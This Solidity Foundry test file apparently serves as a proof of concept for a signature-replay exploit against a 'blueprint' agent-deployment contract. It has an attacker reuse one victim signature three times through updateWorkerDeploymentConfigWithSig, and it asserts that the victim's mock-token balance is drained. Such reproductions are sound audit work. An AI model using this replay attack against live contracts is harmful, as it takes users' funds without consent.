// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L06_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBEEF);
        uint256 cost = 100e18;

        _setupPayment(cost);
        _fundVictim(victim, 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 requestID = _createAndPickup(victim);
        bytes memory sig = _signUpdate();

        uint256 balBefore = mockToken.balanceOf(victim);
        _replay(attacker, requestID, sig, 3);
        uint256 balAfter = mockToken.balanceOf(victim);

        assertEq(balBefore - balAfter, cost * 3, "victim not drained by replay");
    }

    function _setupPayment(uint256 cost) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), cost);
    }

    function _fundVictim(address victim, uint256 amount) private {
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndPickup(address victim) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://example.com", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _signUpdate() private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, "updated-config", "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replay(address attacker, bytes32 requestID, bytes memory sig, uint256 times) private {
        vm.startPrank(attacker);
        for (uint256 i = 0; i < times; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, "updated-config", sig
            );
        }
        vm.stopPrank();
    }
}
